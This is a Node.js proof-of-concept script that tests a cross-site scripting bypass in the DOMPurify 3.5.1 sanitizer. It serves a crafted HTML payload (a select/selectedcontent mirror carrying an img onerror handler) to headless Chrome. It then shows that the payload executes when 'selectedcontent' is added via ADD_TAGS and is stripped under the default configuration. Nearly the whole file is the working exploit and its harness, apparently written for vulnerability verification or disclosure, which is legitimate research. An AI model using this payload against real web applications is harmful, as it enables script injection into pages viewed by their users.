import http from "node:http";
import { execFile } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { promisify } from "node:util";

const execFileAsync = promisify(execFile);
const nodeModulesDir = process.env.DOMPURIFY_NODE_MODULES;
if (!nodeModulesDir || !existsSync(join(nodeModulesDir, "dompurify/package.json"))) {
  console.error("Set DOMPURIFY_NODE_MODULES to a node_modules containing dompurify@3.5.1");
  process.exit(1);
}
const installedVersion = JSON.parse(
  readFileSync(join(nodeModulesDir, "dompurify/package.json"), "utf8"),
).version;
if (installedVersion !== "3.5.1") {
  console.error(`Expected dompurify@3.5.1, found ${installedVersion}`);
  process.exit(1);
}
const purifyBundle = readFileSync(join(nodeModulesDir, "dompurify/dist/purify.min.js"));
const chromePath =
  process.env.CHROME_PATH ??
  "/home/ubuntu/.cache/ms-playwright/chromium-1255/chrome-linux64/chrome";
if (!existsSync(chromePath)) {
  console.error(`Chrome binary not found at ${chromePath}`);
  process.exit(1);
}

const host = "172.31.2.11";
const exploitPort = 39629;
const controlPort = 39630;
const dirty =
  "<select><button><selectedcontent></selectedcontent></button><foo><option selected><img src=x onerror=\"document.documentElement.setAttribute('data-xss','executed')\"></option></foo></select>";

const makePage = (optionsExpression) => `<!doctype html><meta charset="utf-8">
<html><body>
<pre id="version"></pre>
<pre id="support"></pre>
<pre id="clean"></pre>
<pre id="final"></pre>
<div id="sink"></div>
<script src="/purify.min.js"></script>
<script>
document.getElementById('version').textContent = 'DOMPurify.version=' + DOMPurify.version;
document.getElementById('support').textContent = 'HTMLSelectedContentElement=' + typeof HTMLSelectedContentElement;
const dirty = ${JSON.stringify(dirty)};
const clean = DOMPurify.sanitize(dirty, ${optionsExpression});
document.getElementById('clean').textContent = clean;
document.getElementById('sink').innerHTML = clean;
setTimeout(() => {
  document.getElementById('final').textContent = document.getElementById('sink').innerHTML;
}, 500);
</script>
</body></html>`;

const runCase = async (label, port, optionsExpression, expectExecution) => {
  const page = makePage(optionsExpression);
  const server = http.createServer((request, response) => {
    if (request.url === "/purify.min.js") {
      response.writeHead(200, { "content-type": "application/javascript; charset=utf-8" });
      response.end(purifyBundle);
      return;
    }
    if (request.url === "/") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(page);
      return;
    }
    response.writeHead(404, { "content-type": "text/plain" });
    response.end("not found");
  });
  await new Promise((resolveListen) => server.listen(port, host, resolveListen));
  const profile = mkdtempSync(join(tmpdir(), `dompurify-${label}-`));
  try {
    console.log(`case=${label} version=${installedVersion} target=http://${host}:${port}/`);
    console.log(`case=${label} dirty=${dirty}`);
    const { stdout: versionOut } = await execFileAsync(chromePath, ["--version"], {
      encoding: "utf8",
    });
    const { stdout: dom } = await execFileAsync(
      chromePath,
      [
        "--headless=new",
        "--no-sandbox",
        "--disable-gpu",
        "--disable-dev-shm-usage",
        `--user-data-dir=${profile}`,
        "--virtual-time-budget=2500",
        "--dump-dom",
        `http://${host}:${port}/`,
      ],
      { encoding: "utf8", maxBuffer: 10 * 1024 * 1024, timeout: 20000 },
    );
    const decode = (text) =>
      text
        .replaceAll("&lt;", "<")
        .replaceAll("&gt;", ">")
        .replaceAll("&amp;", "&")
        .replaceAll("&quot;", '"');
    const grab = (id) =>
      decode(new RegExp(`<pre id="${id}">([\\s\\S]*?)</pre>`).exec(dom)?.[1] ?? "");
    const executed = dom.includes('data-xss="executed"');
    console.log(`case=${label} browser=${versionOut.trim()}`);
    console.log(`case=${label} support=${grab("support")}`);
    console.log(`case=${label} sanitized=${grab("clean")}`);
    console.log(`case=${label} sink_innerHTML=${grab("final")}`);
    console.log(`case=${label} data_xss_executed=${executed}`);
    console.log(`case=${label} html_tag=${dom.match(/<html[^>]*>/)?.[0] ?? ""}`);
    if (executed !== expectExecution) {
      throw new Error(`unexpected result for ${label}`);
    }
  } finally {
    await new Promise((resolveClose) => server.close(resolveClose));
    rmSync(profile, { recursive: true, force: true });
  }
};

await runCase("default", controlPort, "{}", false);
await runCase("allowed_selectedcontent", exploitPort, "{ADD_TAGS: ['selectedcontent']}", true);
console.log(
  "RESULT: explicit ADD_TAGS selectedcontent mirror executes onerror; default config strips the tag and does not execute",
);
